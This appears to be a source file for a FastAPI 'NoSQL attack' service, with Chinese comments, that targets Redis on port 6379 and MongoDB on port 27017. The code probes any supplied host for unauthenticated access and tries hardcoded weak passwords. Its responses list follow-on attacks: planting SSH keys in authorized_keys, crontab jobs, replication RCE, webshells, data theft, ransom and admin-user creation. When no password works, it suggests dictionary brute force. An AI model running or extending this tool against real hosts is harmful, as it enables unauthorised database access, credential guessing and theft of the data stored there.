#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Redis和MongoDB攻击API
支持: Redis (6379), MongoDB (27017)
"""

from fastapi import APIRouter, HTTPException
from pydantic import BaseModel
from typing import Optional, List, Dict
import asyncio

router = APIRouter(prefix="/api/nosql", tags=["nosql"])


class NoSQLExploitRequest(BaseModel):
    """NoSQL数据库攻击请求"""
    host: str
    port: int
    db_type: str  # redis, mongodb
    timeout: int = 10


# ============================================================================
# Redis (端口6379) 攻击
# ============================================================================

@router.post("/redis/exploit")
async def exploit_redis(request: NoSQLExploitRequest):
    """
    Redis未授权访问/弱密码攻击 (端口6379)
    """
    try:
        # 尝试无密码连接
        result = await try_redis_connection(request.host, request.port, None, request.timeout)
        if result['success']:
            return {
                'success': True,
                'host': request.host,
                'port': request.port,
                'credentials': {
                    'password': '(无密码)',
                    'note': 'Redis未授权访问'
                },
                'message': '✅ Redis未授权访问成功！',
                'redis_info': result.get('info', {}),
                'keys_count': result.get('keys_count', 0),
                'method': result.get('method', 'redis-py'),
                'output': result.get('output', ''),
                'potential_attacks': [
                    '写入SSH公钥获取shell',
                    '写入crontab定时任务',
                    '主从复制RCE',
                    '写入webshell',
                    '数据窃取'
                ],
                'next_steps': [
                    '1. 使用 CONFIG GET dir 获取Redis工作目录',
                    '2. 尝试写入SSH公钥到 ~/.ssh/authorized_keys',
                    '3. 尝试主从复制RCE攻击',
                    '4. 枚举所有keys获取敏感数据'
                ]
            }
        
        # 尝试常见弱密码
        weak_passwords = [
            'redis',
            'password',
            '123456',
            'admin',
            'root',
            'redis123',
            'Password123',
            ''
        ]
        
        for password in weak_passwords:
            result = await try_redis_connection(request.host, request.port, password, request.timeout)
            if result['success']:
                return {
                    'success': True,
                    'host': request.host,
                    'port': request.port,
                    'credentials': {
                        'password': password or '(空密码)',
                        'note': 'Redis弱密码'
                    },
                    'message': f'✅ 成功使用密码 "{password}" 连接Redis',
                    'redis_info': result.get('info', {}),
                    'keys_count': result.get('keys_count', 0),
                    'method': result.get('method', 'redis-py'),
                    'output': result.get('output', ''),
                    'potential_attacks': [
                        '写入SSH公钥获取shell',
                        '写入crontab定时任务',
                        '主从复制RCE',
                        '写入webshell',
                        '数据窃取'
                    ],
                    'next_steps': [
                        '1. 使用 CONFIG GET dir 获取Redis工作目录',
                        '2. 尝试写入SSH公钥到 ~/.ssh/authorized_keys',
                        '3. 尝试主从复制RCE攻击',
                        '4. 枚举所有keys获取敏感数据'
                    ]
                }
        
        return {
            'success': False,
            'host': request.host,
            'port': request.port,
            'message': '❌ Redis需要密码认证，且未找到弱密码',
            'recommendation': '尝试使用字典文件进行暴力破解'
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


async def try_redis_connection(host: str, port: int, password: Optional[str], timeout: int) -> Dict:
    """
    尝试连接Redis
    """
    try:
        import redis
        
        # 创建Redis连接
        r = redis.Redis(
            host=host,
            port=port,
            password=password,
            socket_timeout=timeout,
            socket_connect_timeout=timeout,
            decode_responses=True
        )
        
        # 测试连接
        r.ping()
        
        # 获取Redis信息
        info = {}
        try:
            server_info = r.info('server')
            info = {
                'redis_version': server_info.get('redis_version', 'Unknown'),
                'os': server_info.get('os', 'Unknown'),
                'arch_bits': server_info.get('arch_bits', 'Unknown'),
                'uptime_days': server_info.get('uptime_in_days', 0)
            }
        except:
            pass
        
        # 获取keys数量
        keys_count = 0
        try:
            keys_count = r.dbsize()
        except:
            pass
        
        r.close()
        
        return {
            'success': True,
            'method': 'redis-py',
            'info': info,
            'keys_count': keys_count,
            'output': f'Successfully connected to Redis at {host}:{port}'
        }
        
    except redis.AuthenticationError:
        return {'success': False, 'error': 'Authentication required'}
    except redis.ConnectionError:
        return {'success': False, 'error': 'Connection failed'}
    except ImportError:
        return {'success': False, 'error': 'redis-py not installed', 'recommendation': 'pip install redis'}
    except Exception as e:
        return {'success': False, 'error': str(e)}


# ============================================================================
# MongoDB (端口27017) 攻击
# ============================================================================

@router.post("/mongodb/exploit")
async def exploit_mongodb(request: NoSQLExploitRequest):
    """
    MongoDB未授权访问/弱密码攻击 (端口27017)
    """
    try:
        # 尝试无密码连接
        result = await try_mongodb_connection(request.host, request.port, None, None, request.timeout)
        if result['success']:
            return {
                'success': True,
                'host': request.host,
                'port': request.port,
                'credentials': {
                    'username': '(无认证)',
                    'password': '(无认证)',
                    'note': 'MongoDB未授权访问'
                },
                'message': '✅ MongoDB未授权访问成功！',
                'mongodb_info': result.get('info', {}),
                'databases': result.get('databases', []),
                'method': result.get('method', 'pymongo'),
                'output': result.get('output', ''),
                'potential_attacks': [
                    '数据库枚举',
                    '敏感数据窃取',
                    '数据篡改',
                    '勒索攻击',
                    'NoSQL注入'
                ],
                'next_steps': [
                    '1. 枚举所有数据库',
                    '2. 查找敏感数据（用户、密码、配置）',
                    '3. 检查是否可以写入数据',
                    '4. 尝试创建管理员用户'
                ]
            }
        
        # 尝试常见弱密码
        weak_credentials = [
            ('admin', 'admin'),
            ('admin', 'password'),
            ('admin', '123456'),
            ('root', 'root'),
            ('root', 'password'),
            ('mongodb', 'mongodb'),
            ('user', 'user')
        ]
        
        for username, password in weak_credentials:
            result = await try_mongodb_connection(request.host, request.port, username, password, request.timeout)
            if result['success']:
                return {
                    'success': True,
                    'host': request.host,
                    'port': request.port,
                    'credentials': {
                        'username': username,
                        'password': password,
                        'note': 'MongoDB弱密码'
                    },
                    'message': f'✅ 成功使用 {username}:{password} 连接MongoDB',
                    'mongodb_info': result.get('info', {}),
                    'databases': result.get('databases', []),
                    'method': result.get('method', 'pymongo'),
                    'output': result.get('output', ''),
                    'potential_attacks': [
                        '数据库枚举',
                        '敏感数据窃取',
                        '数据篡改',
                        '勒索攻击',
                        'NoSQL注入'
                    ],
                    'next_steps': [
                        '1. 枚举所有数据库',
                        '2. 查找敏感数据（用户、密码、配置）',
                        '3. 检查是否可以写入数据',
                        '4. 尝试创建管理员用户'
                    ]
                }
        
        return {
            'success': False,
            'host': request.host,
            'port': request.port,
            'message': '❌ MongoDB需要认证，且未找到弱密码',
            'recommendation': '尝试使用字典文件进行暴力破解'
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


async def try_mongodb_connection(host: str, port: int, username: Optional[str], password: Optional[str], timeout: int) -> Dict:
    """
    尝试连接MongoDB
    """
    try:
        from pymongo import MongoClient
        from pymongo.errors import OperationFailure, ServerSelectionTimeoutError
        
        # 构建连接字符串
        if username and password:
            uri = f'mongodb://{username}:{password}@{host}:{port}/'
        else:
            uri = f'mongodb://{host}:{port}/'
        
        # 创建MongoDB连接
        client = MongoClient(
            uri,
            serverSelectionTimeoutMS=timeout * 1000,
            connectTimeoutMS=timeout * 1000
        )
        
        # 测试连接
        server_info = client.server_info()
        
        # 获取数据库列表
        databases = []
        try:
            databases = client.list_database_names()
        except:
            pass
        
        # 获取MongoDB信息
        info = {
            'version': server_info.get('version', 'Unknown'),
            'databases_count': len(databases)
        }
        
        client.close()
        
        return {
            'success': True,
            'method': 'pymongo',
            'info': info,
            'databases': databases[:20],  # 返回前20个数据库
            'output': f'Successfully connected to MongoDB at {host}:{port}'
        }
        
    except OperationFailure:
        return {'success': False, 'error': 'Authentication failed'}
    except ServerSelectionTimeoutError:
        return {'success': False, 'error': 'Connection timeout'}
    except ImportError:
        return {'success': False, 'error': 'pymongo not installed', 'recommendation': 'pip install pymongo'}
    except Exception as e:
        return {'success': False, 'error': str(e)}


# ============================================================================
# 通用NoSQL攻击端点
# ============================================================================

@router.post("/exploit")
async def exploit_nosql(request: NoSQLExploitRequest):
    """
    通用NoSQL数据库攻击
    """
    try:
        db_type = request.db_type.lower()
        
        if db_type == 'redis':
            return await exploit_redis(request)
        elif db_type == 'mongodb':
            return await exploit_mongodb(request)
        else:
            return {
                'success': False,
                'message': f'不支持的NoSQL数据库类型: {db_type}',
                'supported_types': ['redis', 'mongodb']
            }
            
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))
